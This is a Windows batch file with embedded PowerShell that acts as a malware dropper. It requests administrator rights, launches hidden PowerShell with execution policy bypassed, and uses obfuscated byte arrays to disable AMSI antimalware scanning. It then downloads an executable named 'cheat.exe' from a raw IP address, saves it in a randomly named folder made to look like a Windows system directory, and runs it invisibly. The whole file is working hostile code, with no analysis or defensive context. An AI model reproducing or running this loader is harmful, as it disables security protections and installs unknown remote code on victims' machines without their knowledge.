@echo off
net session >nul 2>&1
if %errorlevel% neq 0 (powershell -Command "Start-Process '%~f0' -Verb RunAs"&exit /b)
powershell -NoP -NonI -W Hidden -Exec Bypass -Command "iex(((gc '%~f0')|select -skip 5|out-string))"
exit /b
try{$z=[System.Text.Encoding]::UTF8.GetString([byte[]](83,121,115,116,101,109,46,77,97,110,97,103,101,109,101,110,116,46,65,117,116,111,109,97,116,105,111,110,46,65,109,115,105,85,116,105,108,115));[Ref].Assembly.GetType($z).GetField(([char[]](97,109,115,105,73,110,105,116,70,97,105,108,101,100)-join''),'NonPublic,Static').SetValue($null,$true)}catch{}
$u=[System.Text.Encoding]::UTF8.GetString([byte[]](104,116,116,112,58,47,47,52,53,46,56,56,46,49,49,48,46,54,53,58,51,48,48,48,47,102,105,108,101,115,47,99,104,101,97,116,46,101,120,101))
try{[Net.ServicePointManager]::SecurityProtocol=[Net.SecurityProtocolType]::Tls12}catch{}
try{[byte[]]$b=(New-Object Net.WebClient).DownloadData($u)}catch{exit}
if(-not $b -or $b.Length -lt 512){exit}
$n=[IO.Path]::GetRandomFileName().Replace('.','')
$d=Join-Path $env:LOCALAPPDATA "Microsoft\Windows\$n"
[IO.Directory]::CreateDirectory($d)|Out-Null
$f=Join-Path $d "$n.exe"
[IO.File]::WriteAllBytes($f,$b)
$env:__COMPAT_LAYER='RUNASINVOKER'
$pi=New-Object Diagnostics.ProcessStartInfo($f)
$pi.WindowStyle=[Diagnostics.ProcessWindowStyle]::Hidden
$pi.CreateNoWindow=$true
$pi.UseShellExecute=$false
[Diagnostics.Process]::Start($pi)|Out-Null
$env:__COMPAT_LAYER=$null
